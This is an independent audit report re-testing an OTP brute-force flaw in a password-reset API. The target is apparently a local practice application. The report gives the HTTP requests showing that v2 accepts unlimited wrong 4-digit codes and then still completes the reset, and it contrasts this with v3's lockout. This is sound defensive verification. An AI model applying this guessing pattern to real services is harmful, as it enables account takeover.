# H2 Audit — independent re-test

**Hypothesis:** POST `/identity/api/auth/v2/check-otp` for password-reset OTP verification lacks effective rate limiting or attempt constraints, allowing OTP brute-force / guessing against a reset flow.

**Class:** broken-auth  
**Auditor method:** independent live reproduction (no verifier evidence consulted)  
**Target:** `http://localhost:8888`  
**Date:** 2026-08-03

## Success criteria (auditor-defined)

1. After many consecutive *wrong* OTP submissions to **v2**, the endpoint continues to accept attempts (no lockout / 429 / 503 / “exceeded attempts”).
2. After those failures, the **correct** OTP still succeeds on v2 and completes password reset (proves failures do not invalidate the OTP).
3. Optional contrast: **v3** enforces a finite attempt budget so the same pattern does *not* work there.

## Setup (own test account)

```http
POST /identity/api/auth/signup
{"email":"audith2_1785770674@example.com","name":"AuditH2","number":"9785770674","password":"AuditPass1!"}
→ 200 User registered successfully

POST /identity/api/auth/forget-password
{"email":"audith2_1785770674@example.com"}
→ 200 OTP Sent on the provided email, audith2_1785770674@example.com
```

OTP delivered via MailHog (local gym mail sink): **`0387`** (4-digit numeric space = 10 000 codes).

## Primary test: 25 wrong OTPs on v2, then correct OTP

Request shape:

```http
POST /identity/api/auth/v2/check-otp
Content-Type: application/json

{"email":"audith2_1785770674@example.com","otp":"<guess>","password":"NewPassBrute1!"}
```

### Wrong guesses (attempts 1–25)

All 25 responses were identical in class:

| Metric | Observed |
|--------|----------|
| HTTP status | **500** every attempt |
| Body | `{"message":"Invalid OTP! Please try again..","status":500}` |
| Lockout / rate-limit signal | **None** (no 429, no 503, no “exceeded attempts”) |
| Sample guesses | 1148, 1185, …, 2036 (deliberately ≠ 0387) |

Representative exchange:

```http
POST /identity/api/auth/v2/check-otp
{"email":"audith2_1785770674@example.com","otp":"2036","password":"NewPassBrute1!"}

HTTP/1.1 500
{"message":"Invalid OTP! Please try again..","status":500}
```

### Correct OTP after 25 failures

```http
POST /identity/api/auth/v2/check-otp
{"email":"audith2_1785770674@example.com","otp":"0387","password":"ResetAfterBrute1!"}

HTTP/1.1 200
{"message":"OTP verified","status":200}
```

Login with the new password succeeded (JWT issued), confirming the reset completed after unrestricted guessing:

```http
POST /identity/api/auth/login
{"email":"audith2_1785770674@example.com","password":"ResetAfterBrute1!"}
→ 200 + JWT token for audith2_1785770674@example.com
```

**Interpretation:** v2 does not cap failed OTP attempts, and failed attempts do not invalidate the OTP. With a 4-digit OTP, an attacker can exhaust the space offline-speed over the network without lockout.

## Contrast control: v3 attempt limit (same gym)

Separate account `audith2v3_1785770684@example.com`, OTP **`6647`**, same wrong-guess pattern against **`/identity/api/auth/v3/check-otp`**:

| Attempt | HTTP | Message |
|---------|------|---------|
| 1–9 | 500 | Invalid OTP! Please try again.. |
| **10** | **503** | **You've exceeded the number of attempts.** |
| 11–12 | 500 | ERROR.. |
| Correct OTP after lockout | 500 | ERROR.. (reset blocked) |

So the application *can* enforce attempt limits (v3 does); **v2 does not**.

## Independent source corroboration (read cold, not from verifier)

`OtpServiceImpl.validateOtp` (used by v2) increments `count` on failure but never checks it or invalidates:

- On mismatch: `otp.setCount(otp.getCount() + 1)` + `INVALID_OTP` only.
- On match: password update + OTP set INACTIVE.

`secureValidateOtp` (v3) invalidates when `count == 9` / `> 9` and returns `EXCEED_NUMBER_OF_ATTEMPS` (503).

OTP generation: `OTPGenerator.generateRandom(4)` — four digits.

Controller comments on v2 explicitly describe unrestricted invalid OTP entry; those comments are secondary to the live behavior above.

## Verdict

**audited-confirmed.** Independently reproduced: ≥25 sequential wrong OTPs on `POST /identity/api/auth/v2/check-otp` never lock out; correct OTP still resets the password afterward. 4-digit OTP + no attempt ceiling ⇒ practical brute-force of the password-reset flow.
